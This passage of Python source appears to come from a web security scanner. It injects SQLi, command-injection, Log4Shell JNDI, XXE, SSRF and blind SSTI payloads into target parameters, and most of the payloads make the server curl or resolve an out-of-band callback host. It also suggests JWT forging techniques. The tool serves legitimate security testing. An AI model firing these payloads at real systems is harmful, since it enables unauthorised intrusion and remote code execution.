                    "remediation": "Use parameterised queries; the response content must not depend on injected SQL truth."}
    # 3) time-based (active only; statistical sampling)
    if active:
        baseline_url = _set_param(url, param, "1")
        for tmpl, engine in SQLI_TIME_PROBES[:4]:
            probe = _set_param(url, param, "1" + tmpl % 5)
            if _confirm_time_based(baseline_url, probe, delay=5, samples=4):
                return {"severity": "High", "category": "sqli",
                        "title": f"SQL injection (time-based, {engine}) in '{param}'",
                        "url": probe,
                        "detail": f"`{tmpl % 5}` delayed the response ~5s (Welch t>3 over 4 interleaved "
                                  "samples). Blind SQLi confirmed by timing.",
                        "command": f"sqlmap -u \"{baseline_url}\" -p {param} --batch --technique=T --level 5",
                        "remediation": "Use parameterised queries / prepared statements."}
    return None


def deep_cmdi_param(url: str, param: str, oob: str, active: bool) -> Optional[dict]:
    """Command injection: time-based (local confirm) + OOB callback. Active only."""
    if not active:
        return None
    baseline_url = _set_param(url, param, "1")
    for tmpl in CMDI_TIME_PROBES[:6]:
        probe = _set_param(url, param, "1" + tmpl % 5)
        if _confirm_time_based(baseline_url, probe, delay=5, samples=4):
            return {"severity": "Critical", "category": "rce",
                    "title": f"OS command injection (time-based) in '{param}'",
                    "url": probe,
                    "detail": f"`{tmpl % 5}` delayed the response ~5s (Welch t>3). Likely shell exec of "
                              "user input. Confirm with an OOB callback before reporting.",
                    "command": f'curl -s "{probe.replace("sleep 5","id")}"   # swap sleep→id, then OOB-confirm',
                    "remediation": "Never pass user input to a shell; use exec-array APIs with a fixed binary + args."}
    # OOB command injection — managed session only (so it can auto-confirm/drop).
    # Fire several shell-separator shapes at ONE marker host; a DNS/HTTP hit on it
    # proves blind RCE regardless of which separator the target shell honoured.
    sess = OOB_SESSION
    if oob and sess is not None and sess.started:
        cb, marker = sess.payload("cmdi", {"module": "rce", "url": url, "param": param})
        host = cb.split("://", 1)[-1]
        shapes = [f"1;curl {cb}", f"1|curl {cb}", f"1`curl {cb}`", f"1$(curl {cb})",
                  f"1&&curl {cb}", f"1;nslookup {host}", f"1&nslookup {host}&",
                  f"1%0acurl {cb}"]
        for val in shapes:
            try:
                http_get(_set_param(url, param, val), timeout=8)
            except Exception:
                pass
        return {"severity": "Info", "category": "rce",
                "title": f"Blind RCE (cmdi) probe SENT on '{param}' — awaiting OOB correlation",
                "url": _set_param(url, param, shapes[0]),
                "_oob_marker": marker, "_oob_class": "RCE (command injection)",
                "detail": f"Injected OOB command-execution payloads into '{param}'. If the target shell "
                          "runs them it will resolve/fetch our managed callback and the scan auto-confirms "
                          "this as Critical at the end; no interaction = dropped.",
                "command": f'curl -s "{_set_param(url, param, shapes[0])}"',
                "remediation": "Never pass user input to a shell; use exec-array APIs with a fixed binary + args."}
    return None


def deep_nosqli_param(url: str, param: str, base_status: int) -> Optional[dict]:
    """MongoDB-style operator injection via param[$ne]/[$regex] — differential."""
    for op, val in NOSQLI_PROBES:
        inj = _raw_append(url, param + op, val)
        try:
            st, _, b = http_get(inj, timeout=8)
        except Exception:
            continue
        # a status flip from the normal param, or a login/list that now succeeds
        if st != base_status and st in (200, 201, 302) and base_status in (400, 401, 403, 404, 500):
            return {"severity": "High", "category": "nosqli",
                    "title": f"Possible NoSQL operator injection in '{param}' ({op})",
                    "url": inj,
                    "detail": f"`{param}{op}={val}` changed HTTP {base_status}→{st}. MongoDB operator "
                              "reached the query. Confirm it bypasses auth / returns other users' data.",
                    "command": f'curl -s "{inj}"',
                    "remediation": "Reject object-typed values where a string is expected; cast/validate query params."}
    return None


def deep_lfi_param(url: str, param: str) -> Optional[dict]:
    """Path traversal / LFI — confirmed only when the file content appears."""
    for payload in LFI_PAYLOADS:
        try:
            _, _, b = http_get(_set_param(url, param, payload), timeout=8)
        except Exception:
            continue
        if _lfi_confirmed(b.decode("utf-8", "replace")):
            return {"severity": "High", "category": "lfi",
                    "title": f"Local file inclusion / path traversal in '{param}'",
                    "url": _set_param(url, param, payload),
                    "detail": f"`{param}={payload}` returned real file content (passwd/win.ini/php-src). "
                              "Confirmed file read.",
                    "command": f'curl -s "{_set_param(url, param, payload)}"',
                    "remediation": "Resolve to a canonical path and confirm it stays within an allowed base dir; use basename()."}
    return None


def deep_open_redirect_param(url: str, param: str) -> Optional[dict]:
    """Open redirect — confirmed by an off-site Location header."""
    for payload in OPEN_REDIRECT_PAYLOADS:
        probe = _set_param(url, param, payload)
        try:
            st, h, b = http_get(probe, follow=False, timeout=6)
        except Exception:
            continue
        loc = norm_headers(h).get("location", "")
        if st in (301, 302, 303, 307, 308) and re.search(r"https?://(?:[^/]*\.)?evil\.example\.com", loc):
            return {"severity": "Medium", "category": "open-redirect",
                    "title": f"Open redirect in '{param}'",
                    "url": probe,
                    "detail": f"HTTP {st} → Location: {loc[:90]} (attacker-controlled host). "
                              "Chain to OAuth redirect_uri / token theft for ATO before reporting standalone.",
                    "command": f'curl -si -o /dev/null -w "%{{http_code}} %{{redirect_url}}\\n" "{probe}"',
                    "remediation": "Allowlist redirect targets; permit only relative paths or known hosts."}
    return None


CRLF_ENCODINGS = ["%0d%0a", "%0D%0A", "\r\n", "%250d%250a", "%E5%98%8A%E5%98%8D", "%0d%0a%20"]


def deep_crlf_param(url: str, param: str) -> Optional[dict]:
    """CRLF / HTTP header injection — confirmed only when our injected header
    actually appears in the RESPONSE headers (not merely reflected in the body)."""
    marker = _rand_marker("crlf")
    for enc in CRLF_ENCODINGS:
        payload = f"1{enc}X-Crlf-Inj: {marker}"
        probe = _raw_append(url, param, quote(payload, safe="%"))
        try:
            st, h, _ = http_get(probe, follow=False, timeout=8)
        except Exception:
            continue
        hh = norm_headers(h)
        # the injected header name/value showing up in the response headers = CRLF
        if hh.get("x-crlf-inj", "").strip() == marker or any(
                marker in f"{k}:{v}" for k, v in hh.items() if k.startswith("x-crlf")):
            return {"severity": "Medium", "category": "crlf",
                    "title": f"CRLF / HTTP header injection in '{param}'",
                    "url": probe,
                    "detail": f"Injected `{enc}X-Crlf-Inj: {marker}` via '{param}' and the header "
                              "appeared in the RESPONSE. Can chain to Set-Cookie fixation, cache "
                              "poisoning, or reflected XSS (add a body). Confirm the chain before reporting.",
                    "command": f'curl -sik "{probe}"   # look for the injected X-Crlf-Inj header',
                    "remediation": "Strip/encode CR (%0d) and LF (%0a) from any value placed into a response header or redirect Location."}
    return None


def deep_ssrf_param(url: str, param: str, oob: str, active: bool) -> Optional[dict]:
    """SSRF — OOB callback (active) else flag metadata-reachable param as a lead.

    With a managed interactsh session (OOB_SESSION) the injected probe carries a
    unique marker subdomain; the end-of-scan poll auto-promotes it to CONFIRMED
    if the callback fires and drops it otherwise (see the _oob_marker handling in
    main()). Without a managed session we fall back to the legacy static-string
    callback the user passed via --ssrf-callback."""
    if not (active and oob):
        return None
    sess = OOB_SESSION
    if sess is not None and sess.started:
        cb, marker = sess.payload("ssrf", {"module": "ssrf", "url": url, "param": param})
        target = _set_param(url, param, cb)
        try:
            http_get(target, timeout=10)
        except Exception:
            pass
        return {"severity": "Info", "category": "ssrf",
                "title": f"SSRF probe SENT on '{param}' — awaiting OOB correlation",
                "url": target,
                "_oob_marker": marker, "_oob_class": "SSRF",
                "detail": f"Injected a managed interactsh callback into '{param}'. If the target fetches "
                          "it the scan auto-confirms this at the end; if nothing fires it is dropped.",
                "command": f'curl -s "{target}"',
                "remediation": "Allowlist outbound hosts; block RFC1918 + 169.254.169.254; disable unused URL schemes."}
    # legacy: user-supplied static --ssrf-callback (marker in the path)
    marker = _rand_marker("ssrf")
    cb = oob.rstrip("/") + "/" + marker
    if not cb.startswith("http"):
        cb = "http://" + cb
    try:
        http_get(_set_param(url, param, cb), timeout=10)
    except Exception:
        pass
    return {"severity": "Info", "category": "ssrf",
            "title": f"SSRF probe SENT on '{param}' — UNCONFIRMED, verify OOB listener",
            "url": _set_param(url, param, cb),
            "detail": f"Injected OOB callback into '{param}'. This only records that a probe was "
                      f"SENT — it is NOT a finding. A hit on {oob} for token {marker} CONFIRMS "
                      "SSRF and should then be raised as High by hand; no hit = nothing here.",
            "command": f'curl -s "{_set_param(url, param, cb)}"   # watch interactsh/Collaborator for {marker}',
            "remediation": "Allowlist outbound hosts; block RFC1918 + 169.254.169.254; disable unused URL schemes."}


# Headers commonly logged verbatim by back-ends (where Log4j lookups fire).
LOG4SHELL_HEADERS = ["User-Agent", "Referer", "X-Api-Version", "X-Forwarded-For",
                     "X-Forwarded-Host", "X-Client-IP", "True-Client-IP", "Originating-IP",
                     "X-Requested-With", "Authorization"]


def deep_log4shell_param(url: str, param: str, oob: str, active: bool) -> Optional[dict]:
    """Blind Log4Shell (CVE-2021-44228) — inject ${jndi:…} into the param and the
    commonly-logged headers; a managed-OOB callback proves a vulnerable Log4j is
    resolving the lookup → RCE. Managed session only (so it self-confirms/drops)."""
    if not (active and oob):
        return None
    sess = OOB_SESSION
    if sess is None or not sess.started:
        return None
    cb, marker = sess.payload("l4s", {"module": "rce", "url": url, "param": param})
    host = cb.split("://", 1)[-1]
    payloads = [f"${{jndi:ldap://{host}/a}}",
                f"${{jndi:dns://{host}/a}}",
                f"${{jndi:rmi://{host}/a}}",
                f"${{${{lower:j}}ndi:${{lower:l}}dap://{host}/a}}"]   # WAF-bypass nesting
    for pl in payloads:
        try:
            http_get(_set_param(url, param, pl), timeout=8)
        except Exception:
            pass
    try:
        http_get(url, headers={h: payloads[0] for h in LOG4SHELL_HEADERS}, timeout=8)
    except Exception:
        pass
    return {"severity": "Info", "category": "rce",
            "title": f"Log4Shell/JNDI probe SENT on '{param}' + logged headers — awaiting OOB correlation",
            "url": _set_param(url, param, payloads[0]),
            "_oob_marker": marker, "_oob_class": "Log4Shell (JNDI RCE)",
            "detail": "Injected ${jndi:ldap/dns/rmi://…} into the parameter and the headers back-ends "
                      "usually log. A callback proves the target runs a vulnerable Log4j (CVE-2021-44228) "
                      "and resolved our lookup → remote code execution.",
            "command": f'curl -s -H "User-Agent: {payloads[0]}" "{url}"',
            "remediation": "Upgrade Log4j ≥2.17.1; set log4j2.formatMsgNoLookups=true; strip ${jndi from inputs."}


def oob_xxe_probe(url: str, oob: str, active: bool) -> Optional[dict]:
    """Blind XXE — POST external-entity XML to an endpoint; a managed-OOB callback
    proves the parser resolves external entities (file read / SSRF). Endpoint-level
    (run once per path). Managed session only."""
    if not (active and oob):
        return None
    sess = OOB_SESSION
    if sess is None or not sess.started:
        return None
    cb, marker = sess.payload("xxe", {"module": "xxe", "url": url})
    bodies = [
        # SYSTEM entity expanded in content
        f'<?xml version="1.0"?>\n<!DOCTYPE r [<!ENTITY xxe SYSTEM "{cb}/c">]>\n<r>&xxe;</r>',
        # parameter entity fetched from the DTD subset (fires even without echo)
        f'<?xml version="1.0"?>\n<!DOCTYPE r [<!ENTITY % p SYSTEM "{cb}/p"> %p;]>\n<r>1</r>',
    ]
    sent = False
    for ct in ("application/xml", "text/xml"):
        for b in bodies:
            try:
                http_get(url, method="POST", headers={"Content-Type": ct}, body=b, timeout=8)
                sent = True
            except Exception:
                pass
    if not sent:
        return None
    return {"severity": "Info", "category": "xxe",
            "title": "XXE OOB probe SENT (external-entity XML POST) — awaiting OOB correlation",
            "url": url,
            "_oob_marker": marker, "_oob_class": "XXE (OOB)",
            "detail": "POSTed external-entity XML to this endpoint. A callback proves the XML parser "
                      "resolves external entities (XXE) — chainable to local file read and SSRF.",
            "command": f'curl -s -X POST -H "Content-Type: application/xml" --data-binary @xxe.xml "{url}"',
            "remediation": "Disable DTDs and external-entity resolution in the XML parser (XMLConstants "
                           "FEATURE_SECURE_PROCESSING / disallow-doctype-decl)."}


# Blind SSTI → RCE payloads per engine (each runs `curl <cb>` server-side).
SSTI_OOB_TEMPLATES = [
    ("Jinja2",     "{{{{self.__init__.__globals__.__builtins__.__import__('os').popen('curl {cb}').read()}}}}"),
    ("Freemarker", '${{"freemarker.template.utility.Execute"?new()("curl {cb}")}}'),
    ("Smarty",     "{{system('curl {cb}')}}"),
    ("Mako",       "${{__import__('os').popen('curl {cb}').read()}}"),
    ("Velocity",   "#set($x=$class.inspect('java.lang.Runtime').type.getRuntime().exec('curl {cb}'))"),
]


def deep_ssti_oob_param(url: str, param: str, oob: str, active: bool) -> Optional[dict]:
    """Blind SSTI (no reflected output) — fire engine-specific template payloads
    that shell out to our managed callback. Complements detect_ssti (which proves
    the *reflected* case by arithmetic). Managed session only; Critical on a hit."""
    if not (active and oob):
        return None
    sess = OOB_SESSION
    if sess is None or not sess.started:
        return None
    cb, marker = sess.payload("ssti", {"module": "rce", "url": url, "param": param})
    for _engine, tmpl in SSTI_OOB_TEMPLATES:
        try:
            http_get(_set_param(url, param, tmpl.format(cb=cb)), timeout=8)
        except Exception:
            pass
    return {"severity": "Info", "category": "ssti",
            "title": f"Blind SSTI probe SENT on '{param}' — awaiting OOB correlation",
            "url": url,
            "_oob_marker": marker, "_oob_class": "SSTI (blind RCE)",
            "detail": "Injected template payloads for Jinja2/Freemarker/Smarty/Mako/Velocity that execute "
                      "a server-side curl to our callback. A hit proves the engine evaluates and executes "
                      "user input (template injection → RCE).",
            "command": f'curl -s "{_set_param(url, param, SSTI_OOB_TEMPLATES[0][1].format(cb=cb))}"',
            "remediation": "Never render user input through a template engine; sandbox the engine or "
                           "pre-escape. Confirm/escalate with tplmap or SSTImap."}


def active_param_targets(result: "ScanResult", scan_urls: list, base_url: str,
                         max_urls: int = 40) -> list:
    """Collect parameterised URLs from the whole discovered surface.

    Pulls from result.endpoints (wayback/JS), live hosts and scan URLs. When a
    host has mined param NAMES but no parameterised URL, synthesises test URLs so
    injection still has something to fire at."""
    from urllib.parse import urlsplit, urljoin
    targets, seen = [], set()

    def _real_host(u: str) -> bool:
        """Reject targets with a bogus netloc (e.g. 'https://api/…' built from a
        relative endpoint). A real host has a dot, or is an explicit host:port."""
        net = urlsplit(u).netloc.split("@")[-1]
        host = net.rsplit(":", 1)[0] if ":" in net else net
        return bool(host) and ("." in host or host == "localhost")

    def _add(u):
        if not u or u in seen or not _real_host(u):
            return
        seen.add(u)
        targets.append(u)

    # the explicit base/scan URLs first (a user-supplied --url may carry its own query)
    if "?" in base_url and "=" in base_url.split("?", 1)[1]:
        _add(base_url)
    for u in (result.endpoints or []):
        if "?" in u and "=" in u.split("?", 1)[1]:
            # resolve a RELATIVE endpoint ('api/x?a=1') against the scanned host —
            # never promote its first path segment to a hostname.
            _add(u if u.startswith("http") else urljoin(base_url, "/" + u.lstrip("/")))
    for u in scan_urls:
        if "?" in u and "=" in u.split("?", 1)[1]:
            _add(u)
    # synthesise from mined parameter names against the base URL + known endpoints
    mined = (result.parameters or [])[:12]
    if mined:
        roots = list(dict.fromkeys([base_url] + scan_urls[:3]
                                   + [u for u in (result.endpoints or []) if "?" not in u][:5]))
        for root in roots[:4]:
            root = root if root.startswith("http") else "https://" + root.lstrip("/")
            qs = "&".join(f"{p}=1" for p in mined[:8])
            _add(f"{root}{'&' if '?' in root else '?'}{qs}")
    return targets[:max_urls]


# ── v5.4: serialized-object (deserialization) blob detection ──────────────────
# Spot untrusted serialized objects flowing through parameters/cookies — a classic
# RCE sink. Detection only (no gadget is sent); the finding points at the right tool.
_DESER_SIGNATURES = [
    ("Java (ACED serialized, base64)", r'^rO0AB',              "ysoserial"),
    ("Java (ACED serialized, hex)",    r'^aced0005',           "ysoserial"),
    (".NET BinaryFormatter (base64)",  r'^AAEAAAD',            "ysoserial.net"),
    ("PHP serialized object",          r'^[aOs]:\d+:',         "phpggc"),
    ("Ruby Marshal (base64)",          r'^BAh',                "Universal Ruby deserialization gadget"),
    ("Python pickle (base64)",         r'^(gAN|gASV|gAJ|gAR)', "pickle __reduce__ RCE"),
    ("Node node-serialize",            r'_\$\$ND_FUNC\$\$_',   "node-serialize IIFE payload"),
]


def detect_serialized_blob(value: str):
    """Return (format_name, tool) if `value` looks like a serialized object, else None."""
    if not value or len(value) < 6:
        return None
    try:
        dv = unquote(value.strip())
    except Exception:
        dv = value.strip()
    for name, pat, tool in _DESER_SIGNATURES:
        if re.search(pat, dv):
            return (name, tool)
    return None


_HEADER_SQLI_HEADERS = ["X-Forwarded-For", "User-Agent", "Referer",
                        "X-Forwarded-Host", "X-Real-IP", "X-Client-IP"]


def deep_header_sqli(url: str):
    """Inject a quote into common request headers and flag a DB error signature that
    is NOT in the baseline — a header-based SQLi lead (confirm before claiming)."""
    try:
        _st, _h, base_b = http_get(url, timeout=8)
        base_sig = _sqli_error_signature(base_b.decode("utf-8", "replace"))
    except Exception:
        base_sig = None
    for hdr in _HEADER_SQLI_HEADERS:
        try:
            _st, _h, body = http_get(url, headers={hdr: "1'\"`"}, timeout=8)
        except Exception:
            continue
        engine = _sqli_error_signature(body.decode("utf-8", "replace"))
        if engine and engine != base_sig:
            return {"severity": "High", "category": "sqli",
                "title": f"SQL error provoked via `{hdr}` header ({engine})",
                "url": url,
                "evidence": (f"Injecting a quote into the `{hdr}` header surfaced a {engine} error "
                             f"absent from the baseline — header-based SQLi lead. Confirm with a "
                             f"boolean/time-based differential before reporting."),
                "command": f"curl -si '{url}' -H \"{hdr}: 1'\\\"\\`\"",
                "remediation": "Parameterise queries; never build SQL from request headers."}
    return None


def run_deep_injection(targets: list, oob: str = "", active: bool = False,
                       max_params: int = 8) -> list:
    """Drive every per-param deep check across the discovered parameterised URLs."""
    from urllib.parse import urlsplit, parse_qsl
    findings, tested = [], set()
    for url in targets:
        try:
            pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True)
        except Exception:
            pairs = []
        params = [k for k, _ in pairs]
        # deserialization: inspect VALUES for serialized-object blobs
        for k, v in pairs:
            blob = detect_serialized_blob(v)
            if not blob:
                continue
            dkey = (urlsplit(url).netloc + urlsplit(url).path, k, "deser")
            if dkey in tested:
                continue
            tested.add(dkey)
            name, tool = blob
            findings.append({"severity": "High", "category": "deserialization",
                "title": f"Serialized object in parameter `{k}` ({name})",
                "url": url,
                "evidence": (f"Parameter `{k}` carries a {name} blob — if the server deserializes it, "
                             f"this is a likely RCE sink. Value: {v[:60]}..."),
                "command": f"# craft a gadget with {tool}; confirm via OOB callback before claiming RCE",
                "remediation": "Never deserialize untrusted input; use signed/allow-listed JSON."})
        if not params:
            continue
        # header-based SQLi — only on dynamic (parameterised) endpoints, one per path
        hkey = (urlsplit(url).netloc + urlsplit(url).path, "__hdrsqli__")
        if hkey not in tested:
            tested.add(hkey)
            try:
                hf = deep_header_sqli(url)
            except Exception:
                hf = None
            if hf:
                findings.append(hf)
        # XXE OOB — endpoint-level (POST XML body), one probe per path
        xkey = (urlsplit(url).netloc + urlsplit(url).path, "__xxe__")
        if xkey not in tested:
            tested.add(xkey)
            try:
                xf = oob_xxe_probe(url, oob, active)
            except Exception:
                xf = None
            if xf:
                findings.append(xf)
        base_status, base_len = _body_len(url)
        for param in params[:max_params]:
            key = (urlsplit(url).netloc + urlsplit(url).path, param)
            if key in tested:
                continue
            tested.add(key)
            for fn in (
                lambda: deep_sqli_param(url, param, base_status, base_len, active),
                lambda: deep_lfi_param(url, param),
                lambda: deep_nosqli_param(url, param, base_status),
                lambda: deep_open_redirect_param(url, param),
                lambda: deep_crlf_param(url, param),
                lambda: deep_cmdi_param(url, param, oob, active),
                lambda: deep_ssrf_param(url, param, oob, active),
                lambda: deep_log4shell_param(url, param, oob, active),
                lambda: deep_ssti_oob_param(url, param, oob, active),
            ):
                try:
                    f = fn()
                except Exception:
                    f = None
                if f:
                    findings.append(f)
    return findings


# ── NEW: Wayback canary parameter extraction ──────────────────────────────────
def fetch_wayback_params(domain: str, limit: int = 200) -> list:
    """
    Fetch parameterised URLs from Wayback Machine CDX API.
    Returns deduplicated list of parameter names seen historically.
    """
    urls_with_params = []
    try:
        cdx_url = (
            f"http://web.archive.org/cdx/search/cdx"
            f"?url={domain}/*&output=text&fl=original&filter=statuscode:200"
            f"&filter=original:.*%3F.*&limit={limit}&collapse=urlkey"
        )
        st, _, b = http_get(cdx_url, timeout=20)
        if st == 200:
            for line in b.decode("utf-8","replace").splitlines():
                line = line.strip()
                if "?" in line:
                    urls_with_params.append(line)
    except Exception:
        pass
    return urls_with_params

def mine_parameters(urls: list) -> list:
    """Extract unique parameter names from a list of URLs."""
    params = set()
    for url in urls:
        try:
            parsed = urlparse(url)
            if parsed.query:
                for key in parse_qs(parsed.query).keys():
                    if 2 <= len(key) <= 30 and re.match(r'^[a-zA-Z0-9_\-]+$', key):
                        params.add(key)
        except Exception:
            pass
    return sorted(params)

# ── NEW: IDN homoglyph domain check ──────────────────────────────────────────
def check_idn_homoglyphs(domain: str) -> list:
    """
    Check for common IDN lookalike domains that could be used for phishing.
    Tests a small set of high-risk substitutions.
    """
    findings = []
    base = domain.split(".")[0]
    tld  = ".".join(domain.split(".")[1:])

    subs = {
        'o': ['0', 'ο', 'о'],  # ASCII 0, Greek omicron, Cyrillic o
        'a': ['а', 'ą'],
        'e': ['е', 'ё'],
        'i': ['1', 'і', 'ı'],
        'l': ['1', 'I'],
        'c': ['с'],
    }

    candidates = set()
    for i, char in enumerate(base.lower()):
        if char in subs:
            for rep in subs[char][:1]:  # limit to 1 per char to avoid explosion
                candidate = base[:i] + rep + base[i+1:]
                candidates.add(f"{candidate}.{tld}")

    registered = []
    for candidate in list(candidates)[:8]:
        try:
            socket.gethostbyname(candidate)
            registered.append(candidate)
        except socket.gaierror:
            pass  # not registered

    if registered:
        findings.append({
            "severity": "Medium",
            "category": "idn-homoglyph",
            "title": f"IDN lookalike domain(s) registered: {', '.join(registered)}",
            "url": f"https://{domain}",
            "evidence": f"Domains resolve: {', '.join(registered)}",
            "command": "\n".join([f"dig +short A {d}" for d in registered]),
            "remediation": "Register lookalike domains defensively; monitor brand domains via cert transparency logs",
        })

    return findings

# ── v2.5 preserved helpers ────────────────────────────────────────────────────
def audit_jwt_token(token: str, source_url: str) -> list:
    findings = []
    parts = token.strip().split(".")
    if len(parts) < 2: return findings
    try:
        hdr_b64 = parts[0] + "=" * (-len(parts[0]) % 4)
        header  = json.loads(base64.urlsafe_b64decode(hdr_b64).decode("utf-8","replace"))
        payload_b64 = parts[1] + "=" * (-len(parts[1]) % 4)
        payload = json.loads(base64.urlsafe_b64decode(payload_b64).decode("utf-8","replace"))
        alg = str(header.get("alg","")).lower()
        if alg == "none":
            findings.append({"severity":"Critical","category":"jwt","type":"jwt",
                "title":"JWT alg:none — signature bypass",
                "url":source_url,"detail":"alg:none accepted","command":f'# Strip signature from JWT and set alg to none',"remediation":"Reject alg:none JWTs"})
        elif alg.startswith("hs"):
            findings.append({"severity":"Info","category":"jwt","type":"jwt",
                "title":f"JWT uses symmetric HMAC ({alg.upper()})",
                "url":source_url,"detail":f"Header: {json.dumps(header)}","command":"hashcat -a 0 -m 16500 <jwt> rockyou.txt","remediation":"Prefer RS256/ES256"})
        elif alg.startswith(("rs","es","ps")):
            # Asymmetric → classic alg-confusion: re-sign with the public key as
            # an HMAC secret and switch alg to HS256 (CVE-2016-5431 class).
            findings.append({"severity":"Medium","category":"jwt","type":"jwt",
                "title":f"JWT alg-confusion surface ({alg.upper()}) — test RS→HS downgrade",
                "url":source_url,"detail":f"Header alg={alg}; if the server also accepts HS256, sign with the leaked/served public key as the HMAC secret.",
                "command":"# fetch the public key (jwks_uri / .pem), then:\n# jwt_tool <jwt> -X k -pk public.pem   (or python-jwt HS256 with pubkey bytes)",
                "remediation":"Pin the expected algorithm server-side; never let the token's own header choose RS vs HS."})
        # kid / jku / x5u header injection surface (CVE-2018-0114 class).
        kid = header.get("kid")
        if kid is not None:
            findings.append({"severity":"Low","category":"jwt","type":"jwt",
                "title":"JWT 'kid' header present — test path traversal / SQLi key injection",
                "url":source_url,"detail":f"kid={kid!r}. If kid selects a key file/row, try ../../dev/null + empty sig, or SQLi to control the key.",
                "command":"# kid: '../../../dev/null' with empty HMAC secret; or kid SQLi 'x' UNION SELECT 'key'--",
                "remediation":"Treat kid as an opaque allow-listed id; never use it in a path or query."})
        for hdr_key, label in (("jku","jku"),("x5u","x5u")):
            if header.get(hdr_key):
                findings.append({"severity":"High","category":"jwt","type":"jwt",
                    "title":f"JWT '{label}' header set — remote key / SSRF injection surface",
                    "url":source_url,"detail":f"{label}={header.get(hdr_key)!r}. If the server fetches this URL for the verification key, point it at an attacker-hosted JWKS to forge any token.",
                    "command":f"# host your own JWKS, set {label} to it, re-sign; also test SSRF to internal hosts",
                    "remediation":f"Remove {label} support or allow-list a single trusted key URL."})
        sensitive_keys = [k for k in payload.keys() if any(w in k.lower() for w in ["pass","secret","priv","email","role","admin"])]
        if sensitive_keys:
            findings.append({"severity":"Low","category":"jwt","type":"jwt",
                "title":f"JWT exposes sensitive claims: {', '.join(sensitive_keys[:4])}",
                "url":source_url,"detail":f"Claims: {', '.join(sensitive_keys)}","command":"","remediation":"Don't store secrets in JWT payload"})
    except Exception: pass
    return findings

def audit_cookie(name: str, value: str, raw_cookie_str: str, base_url: str) -> list:
    findings = []
    parts  = [p.strip() for p in raw_cookie_str.split(";")]
    attrs  = {p.split("=")[0].lower(): (p.split("=")[1] if "=" in p else True) for p in parts}
    is_session = any(k in name.lower() for k in ["sess","auth","token","jwt","id","login","user","csrf"])
    if "secure" not in attrs and base_url.startswith("https:"):
        findings.append({"severity":"Medium" if is_session else "Low","category":"cookies",
            "title":f"Cookie '{name}' lacks Secure flag","url":base_url,"evidence":raw_cookie_str[:120],
            "command":f'curl -si "{base_url}" | grep -i "Set-Cookie"',"remediation":"Add Secure attribute"})
    if is_session and "httponly" not in attrs:
        findings.append({"severity":"Medium","category":"cookies",
            "title":f"Cookie '{name}' lacks HttpOnly flag (XSS risk)","url":base_url,"evidence":raw_cookie_str[:120],
            "command":f'curl -si "{base_url}" | grep -i "Set-Cookie"',"remediation":"Add HttpOnly attribute"})
    if "samesite" not in attrs:
        findings.append({"severity":"Low","category":"cookies",
            "title":f"Cookie '{name}' lacks SameSite attribute","url":base_url,"evidence":raw_cookie_str[:120],
            "command":f'curl -si "{base_url}" | grep -i "Set-Cookie"',"remediation":"Set SameSite=Lax or Strict"})
    return findings

def audit_dns_security(domain: str) -> list:
    findings = []
    if not HAS_DNS: return findings
    txt_records, dmarc_records, caa_records = [], [], []
    try:
        for r in dns.resolver.resolve(domain,"TXT"): txt_records.append(str(r).strip('"'))
    except Exception: pass
    try:
        for r in dns.resolver.resolve(f"_dmarc.{domain}","TXT"): dmarc_records.append(str(r).strip('"'))
    except Exception: pass
    try:
        for r in dns.resolver.resolve(domain,"CAA"): caa_records.append(str(r))
    except Exception: pass
    spf = [t for t in txt_records if "v=spf1" in t]
    if not spf:
        findings.append({"severity":"Low","category":"dns-sec","title":f"DNS: Missing SPF record on {domain}","url":f"dns://{domain}","evidence":"No SPF found","command":f"dig +short TXT {domain}","remediation":"Publish SPF TXT record"})
    elif "+all" in spf[0]:
        findings.append({"severity":"Medium","category":"dns-sec","title":"DNS: Insecure SPF +all allows any sender","url":f"dns://{domain}","evidence":spf[0],"command":f"dig +short TXT {domain}","remediation":"Change to -all"})
    if not dmarc_records:
        findings.append({"severity":"Low","category":"dns-sec","title":f"DNS: Missing DMARC record","url":f"dns://_dmarc.{domain}","evidence":"No DMARC found","command":f"dig +short TXT _dmarc.{domain}","remediation":"Publish DMARC record"})
    else:
        dm = dmarc_records[0]
        if "p=none" in dm:
            findings.append({"severity":"Info","category":"dns-sec","title":"DNS: DMARC p=none (monitor only)","url":f"dns://_dmarc.{domain}","evidence":dm,"command":f"dig +short TXT _dmarc.{domain}","remediation":"Advance to p=quarantine or p=reject"})
    if not caa_records:
        findings.append({"severity":"Info","category":"dns-sec","title":f"DNS: CAA record not configured","url":f"dns://{domain}","evidence":"No CAA records","command":f"dig +short CAA {domain}","remediation":"Configure CAA records"})
    return findings

def deep_fingerprint_tech(url: str, hdrs: dict, html_text: str = "") -> list:
    h = norm_headers(hdrs)
    tech = set()
    if h.get("server"): tech.add(f"Server: {h.get('server')}")
    if h.get("cf-ray") or h.get("server","") == "cloudflare": tech.add("Cloudflare CDN & WAF")
    if h.get("x-vercel-id"): tech.add("Vercel Edge Platform")
    if h.get("x-amz-request-id"): tech.add("AWS")
    if h.get("x-powered-by"): tech.add(f"Powered-By: {h.get('x-powered-by')}")
    if html_text:
        if "__NEXT_DATA__" in html_text or "/_next/" in html_text:
            m = re.search(r'content=["\']Next\.js\s*([0-9\.]+)["\']', html_text)
            tech.add(f"Next.js{' v'+m.group(1) if m else ''}")
        elif "react" in html_text.lower() or "data-reactroot" in html_text: tech.add("React.js")
        if "vue" in html_text.lower() and "__vue" in html_text: tech.add("Vue.js")
        if "angular" in html_text.lower() and "ng-" in html_text: tech.add("Angular")
        if "tailwind" in html_text.lower() or "items-center" in html_text: tech.add("Tailwind CSS")
        if "authjs" in html_text.lower() or "__host-authjs" in str(hdrs).lower(): tech.add("Auth.js")
        if "sentry" in html_text.lower(): tech.add("Sentry")
        if "google-analytics.com" in html_text or "googletagmanager.com" in html_text: tech.add("Google Analytics/GTM")
        if "stripe.com/v3" in html_text: tech.add("Stripe Payments")
        if "intercom" in html_text.lower(): tech.add("Intercom")
    return sorted(list(tech))

OAUTH_REDIRECT_PATTERN = re.compile(r"""(?:['"])([^"'\s]*(?:callbackUrl|redirect_uri|redirect_url|return_to|next|returnTo)[^"'\s]*|/api/auth/callback/[a-zA-Z0-9_\-]+|[a-zA-Z0-9_\-]+\.apps\.googleusercontent\.com)(?:['"])""")
API_ENDPOINT_PATTERN  = re.compile(r'["\'](/(?:api|v[0-9]|rest|graphql|admin|auth|oauth|user|webhook|settings|config)[a-zA-Z0-9_\-/\.]+[\?a-zA-Z0-9_\-=&]*)["\']')

def extract_oauth_and_redirects(js_text: str) -> list:
    results = set()
    for m in OAUTH_REDIRECT_PATTERN.finditer(js_text):
        for g in m.groups():
